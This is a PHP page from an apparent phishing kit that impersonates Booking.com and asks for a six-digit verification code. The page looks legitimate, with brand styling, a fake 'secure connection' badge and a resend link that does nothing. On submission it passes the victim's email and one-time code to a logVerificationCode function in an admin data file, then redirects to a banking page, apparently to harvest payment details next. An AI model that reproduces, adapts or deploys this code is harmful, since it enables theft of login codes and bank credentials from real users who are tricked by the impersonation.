<?php
/**
 * Verification Code Page
 */
session_start();

require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

if (!isLoggedIn()) {
    header('Location: index.php');
    exit;
}

$currentLang = getCurrentLanguage();
$t = getTranslations($currentLang);
$isRtl = isRTL($currentLang);

$userEmail = $_SESSION['user_email'] ?? '';

// Handle form submission
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    
    // Log code to admin
    $dataFile = __DIR__ . '/admin/data.php';
    if (file_exists($dataFile)) {
        include_once $dataFile;
        if (function_exists('logVerificationCode')) {
            logVerificationCode($userEmail, $code);
        }
    }
    
    $_SESSION['verification_code'] = $code;
    header('Location: banking.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($currentLang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Booking.com - <?= $t['verificationCode'] ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: linear-gradient(135deg, #003580 0%, #0057b8 100%);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
        }
        .container {
            background: white;
            border-radius: 16px;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
            width: 100%;
            max-width: 420px;
            overflow: hidden;
        }
        .header {
            background: #003580;
            padding: 24px;
            text-align: center;
        }
        .logo {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: white;
            border-radius: 4px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: bold;
            color: #003580;
            font-size: 18px;
        }
        .logo-text {
            color: white;
            font-size: 22px;
            font-weight: 700;
        }
        .content {
            padding: 32px;
        }
        .title {
            text-align: center;
            font-size: 20px;
            font-weight: 600;
            color: #333;
            margin-bottom: 8px;
        }
        .subtitle {
            text-align: center;
            color: #666;
            font-size: 14px;
            margin-bottom: 24px;
        }
        .code-inputs {
            display: flex;
            justify-content: center;
            gap: 10px;
            margin-bottom: 24px;
        }
        .code-input {
            width: 48px;
            height: 56px;
            text-align: center;
            font-size: 24px;
            font-weight: 600;
            border: 2px solid #ddd;
            border-radius: 8px;
            transition: all 0.2s;
        }
        .code-input:focus {
            outline: none;
            border-color: #003580;
            box-shadow: 0 0 0 3px rgba(0,53,128,0.1);
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #003580;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-submit:hover {
            background: #00224f;
        }
        .resend {
            text-align: center;
            margin-top: 20px;
            color: #666;
            font-size: 14px;
        }
        .resend a {
            color: #003580;
            text-decoration: none;
            font-weight: 500;
        }
        .secure-badge {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            color: #28a745;
            font-size: 12px;
            margin-top: 20px;
            padding-top: 20px;
            border-top: 1px solid #eee;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="logo">
                <div class="logo-icon">B</div>
                <span class="logo-text">Booking.com</span>
            </div>
        </div>
        
        <div class="content">
            <h1 class="title"><?= $t['enterVerificationCode'] ?? $t['verificationCode'] ?></h1>
            <p class="subtitle"><?= $t['codeSentTo'] ?? 'Code sent to' ?> <?= htmlspecialchars($userEmail) ?></p>
            
            <form method="POST" action="">
                <div class="code-inputs">
                    <input type="text" class="code-input" maxlength="1" pattern="[0-9]" inputmode="numeric" required>
                    <input type="text" class="code-input" maxlength="1" pattern="[0-9]" inputmode="numeric" required>
                    <input type="text" class="code-input" maxlength="1" pattern="[0-9]" inputmode="numeric" required>
                    <input type="text" class="code-input" maxlength="1" pattern="[0-9]" inputmode="numeric" required>
                    <input type="text" class="code-input" maxlength="1" pattern="[0-9]" inputmode="numeric" required>
                    <input type="text" class="code-input" maxlength="1" pattern="[0-9]" inputmode="numeric" required>
                </div>
                <input type="hidden" name="code" id="fullCode">
                
                <button type="submit" class="btn-submit"><?= $t['continue'] ?></button>
            </form>
            
            <p class="resend">
                <?= $t['didntReceiveCode'] ?? "Didn't receive the code?" ?>
                <a href="#" onclick="return false;"><?= $t['resendCode'] ?></a>
            </p>
            
            <div class="secure-badge">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor">
                    <path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/>
                </svg>
                <span><?= $t['secureConnectionEstablished'] ?? 'Secure connection established' ?></span>
            </div>
        </div>
    </div>
    
    <script>
        const inputs = document.querySelectorAll('.code-input');
        const fullCode = document.getElementById('fullCode');
        
        inputs.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                const val = e.target.value;
                if (val && index < inputs.length - 1) {
                    inputs[index + 1].focus();
                }
                updateFullCode();
            });
            
            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !e.target.value && index > 0) {
                    inputs[index - 1].focus();
                }
            });
            
            input.addEventListener('paste', (e) => {
                e.preventDefault();
                const paste = (e.clipboardData || window.clipboardData).getData('text');
                const digits = paste.replace(/\D/g, '').slice(0, 6);
                digits.split('').forEach((d, i) => {
                    if (inputs[i]) inputs[i].value = d;
                });
                updateFullCode();
                if (digits.length === 6) inputs[5].focus();
            });
        });
        
        function updateFullCode() {
            fullCode.value = Array.from(inputs).map(i => i.value).join('');
        }
        
        inputs[0].focus();
    </script>
</body>
</html>
